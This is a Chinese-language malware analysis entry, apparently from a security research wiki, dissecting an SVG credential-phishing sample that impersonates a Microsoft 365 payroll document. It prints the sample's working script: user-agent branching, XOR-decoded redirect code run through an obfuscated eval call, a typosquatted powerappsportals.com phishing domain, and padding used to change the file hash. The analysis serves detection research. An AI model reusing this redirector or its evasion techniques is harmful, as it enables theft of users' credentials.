# [sample] WebPhish_SVG_PowerApps365_a7184bef：滥用微软 powerappsportals.com 与双端 UA 分流的仿冒 M365 登录 SVG 样本

* **攻击类型**：Web 凭据钓鱼（Credential Phishing）· 合法云域（Microsoft Power Apps Portals）托管拼写仿冒子域、UA 双端分流与 XOR+Padding 规避
* **活跃时间与地区**：2025-10-21（MalwareBazaar 首次捕获）· 面向企业员工薪酬福利通知场景 · 单包离线实样（32,409 字节）
* **涉事软件与样本**：
  * **诱饵文件名（原始捕获元数据）**：`Revised _payment_and_Benefitschart.pdf______-.svg`（伪装薪酬与福利修订图表 PDF 文档）
  * **恶意家族**：`SVG-PowerAppsM365Phish`
  * **滥用云域与仿冒域名**：`https://loginmicrosft365[.]powerappsportals[.]com`（寄生于微软官方 Power Apps Portals 主域 `powerappsportals.com`，子域刻意拼写缺失字母 `o` 仿冒 `microsoft365`）
  * **样本 SHA-256**：`a7184bef39523bef32683ef7af440a5b2235e83e7fb83c6b7ee5f08286731892`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/SVG-PowerAppsM365Phish_a7184bef3952_a7184bef39523bef32683ef7af440a5b2235e83e7fb83c6b7ee5f08286731892.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/SVG-PowerAppsM365Phish_a7184bef39523bef.svg`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：薪酬福利主题附件诱饵与“安全文档查看器”界面渲染

* **行为序列与强迫交互**：
  1. 攻击者以伪装为修订版薪酬福利表的多下划线双扩展名文件 `Revised _payment_and_Benefitschart.pdf______-.svg`（32,409 字节）投递目标，并在文件尾部填充逾 340 行重复 `Padding padding padding...` 文本以膨胀体积、变更文件哈希。
  2. 当目标在浏览器中打开该 SVG 附件时，页面利用 `<linearGradient>` 浅蓝渐变与 `<filter id="shadow">` 投影渲染名为 `Secure Document Viewer` 的虚线边框卡片，提示受保护文档禁止分发，并诱导点击中心蓝色按钮查看正本。
* **真实诱骗原话 / 界面文案**：

> **【SVG 安全文档查看器（Secure Document Viewer）界面文案】**
> * `"Secure Document Viewer"`（中文直译：「安全文档查看器」）
> * `"Click here to view document / (Mobile device detected)"`（中文直译：「点击此处查看文档 /（检测到移动设备）」）
> * `"Loading secure content... / (Desktop device detected - content loading)"`（中文直译：「正在加载安全内容…… /（检测到桌面设备 - 正在加载内容）」）
> * `"Protected content - Do not distribute"`（中文直译：「受保护内容 - 请勿分发」）

![阶段 1 实景（本机实拍 · 脱机浏览器实测渲染，SHA-256 前缀 a7184bef3952）：浅蓝渐变虚线边框卡片，标题为 Secure Document Viewer，蓝色按钮显示“Click here to view document”及“(Mobile device detected)”，底部标注“Protected content - Do not distribute”](../../assets/samples/web/a7184bef3952_offline_browser.png)

#### 阶段 2：UA 双端分流与 XOR 解密重定向至微软云仿冒子域

* **行为序列与强迫交互**：
  1. 内嵌 `<script>` 通过正则表达式 `/Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(navigator.userAgent)` 检测设备类型。
  2. **移动端分支**：保持 `#mobileLink` 可见并隐藏桌面端元素，受害者点击蓝色 `"Click here to view document"` 按钮后直接跳转至 `<a href="https://loginmicrosft365[.]powerappsportals[.]com">`。
  3. **桌面端分支**：切换显示 `"Loading secure content..."` 提示，并将 140 位十六进制密文 `K` 与 24 字节密钥 `F` 逐字节异或解密为 `window.location.href = 'https://loginmicrosft365.powerappsportals.com';`，随即通过拼接字符串构造的 `eval` 自动执行跳转，借助微软合法根域名 `*.powerappsportals.com` 绕过传统域名信誉黑名单。
* **真实诱骗原话 / 界面文案**：桌面端界面在跳转前切换显示 `"Loading secure content... / (Desktop device detected - content loading)"`（中文直译：「正在加载安全内容…… /（检测到桌面设备 - 正在加载内容）」）。

#### 阶段 3：合法云域仿冒登录框与企业邮箱凭据窃取（同序列界面参照）

* **行为序列与强迫交互**：
  1. 跳转落地后，`loginmicrosft365[.]powerappsportals[.]com` 呈现与微软企业办公体系一致的授权登录界面，以查阅薪酬福利文档需核验 Microsoft 365 工作邮箱口令为由采集受害者凭据（注：本本地 SVG 样本本身不包含外域落地页表单，下图为同序列企业工作邮箱凭据核验框参照）。
* **真实诱骗原话 / 界面文案**：本地离线 SVG 样本未包含外域登录框页面源码；同序列参照弹窗提示 `"Protected from unauthorized access: Sign in with correct email credentials to view Document."`（中文直译：「防止未授权访问：请使用正确的邮箱凭据登录以查看文档。」）。

![阶段 3 实景（同序列界面参照 · 文档诱饵跳转后的企业工作邮箱口令核验框）：灰色遮罩弹窗伪装 Microsoft Excel，提示核验邮箱凭据以查看文档，含预填邮箱栏、Enter Password 与绿色 View File 按钮](../../assets/samples/web/5102722bb679_offline_browser.png)

---

### 真实样本静态逆向与代码对抗特征

* **UA 分流、Hex-XOR 解密与间接 `eval` 调用**：移动端分支直接暴露于 `<a id="mobileLink">`，而桌面端分支通过异或解密并拼接 `['\x65', '\x76', '\x61', '\x6c'].join('')` 动态执行：

```xml
<a id="mobileLink" href="https://loginmicrosft365.powerappsportals.com" target="_blank">
  ...
  <text ...>Click here to view document</text>
  <text ...>(Mobile device detected)</text>
</a>

<script>
<![CDATA[
  (function() {
    function isMobile() {
      return /Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(navigator.userAgent);
    }
    if (isMobile()) {
      document.getElementById('mobileLink').setAttribute('display', 'inline');
      document.getElementById('desktopContent').setAttribute('display', 'none');
    } else {
      document.getElementById('mobileLink').setAttribute('display', 'none');
      document.getElementById('desktopContent').setAttribute('display', 'inline');
      const F = "4d97103b79df493f855a58da",
      K = "430d57535e471d0e585a05125d565d4850475007150544465c104d47420a1c4d5b56030f5a545a054a5a4607410b52541a14564054425212474a1409464d520a4b1b560e581f5f";
      let S = "", u = 0;
      for (let C = 0; C < K.length; C += 2) {
        const z = parseInt(K[C] + K[C + 1], 16) ^ F.charCodeAt(u++ % F.length);
        S += String.fromCodePoint(z);
      }
      // S 解密结果：window.location.href = 'https://loginmicrosft365.powerappsportals.com';
      const H = ['\x65', '\x76', '\x61', '\x6c'].join('');
      (0, this[H])(S);
    }
  })();
]]>
</script>
```

* **尾部垃圾文本哈希稀释**：自第 100 行至第 443 行连续填充 `Padding padding padding...` 文本块，在不影响 SVG 矢量画布渲染的前提下，使单次投递可快速变换文件大小与 SHA-256 签名。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无外部权威网页报告链接（本档案为 MalwareBazaar 在野捕获离线样本逆向分析归档；关联母事件：[滥用SharePoint与DocuSign合法域名托管受限文档绕过网关钓鱼](./%5B%E4%BA%8B%E4%BB%B6%5D%20%E6%BB%A5%E7%94%A8SharePoint%E4%B8%8EDocuSign%E5%90%88%E6%B3%95%E5%9F%9F%E5%90%8D%E6%89%98%E7%AE%A1%E5%8F%97%E9%99%90%E6%96%87%E6%A1%A3%E7%BB%95%E8%BF%87%E7%BD%91%E5%85%B3%E9%92%93%E9%B1%BC.md)）
* **真实下载样本**：
  * 样本池：`MalwareBazaar_Live`（捕获日期 `2025-10-21`）
  * SHA-256：`a7184bef39523bef32683ef7af440a5b2235e83e7fb83c6b7ee5f08286731892`
  * 本地样本总库（原始压缩包）：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/SVG-PowerAppsM365Phish_a7184bef3952_a7184bef39523bef32683ef7af440a5b2235e83e7fb83c6b7ee5f08286731892.zip`
  * 本地样本总库（解包载荷）：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/SVG-PowerAppsM365Phish_a7184bef39523bef.svg`
  * 语料归档路径：[a7184bef39523bef32683ef7af440a5b2235e83e7fb83c6b7ee5f08286731892.svg](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/a7184bef39523bef/a7184bef39523bef32683ef7af440a5b2235e83e7fb83c6b7ee5f08286731892.svg) / [a7184bef39523bef32683ef7af440a5b2235e83e7fb83c6b7ee5f08286731892.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/a7184bef39523bef/a7184bef39523bef32683ef7af440a5b2235e83e7fb83c6b7ee5f08286731892.zip)
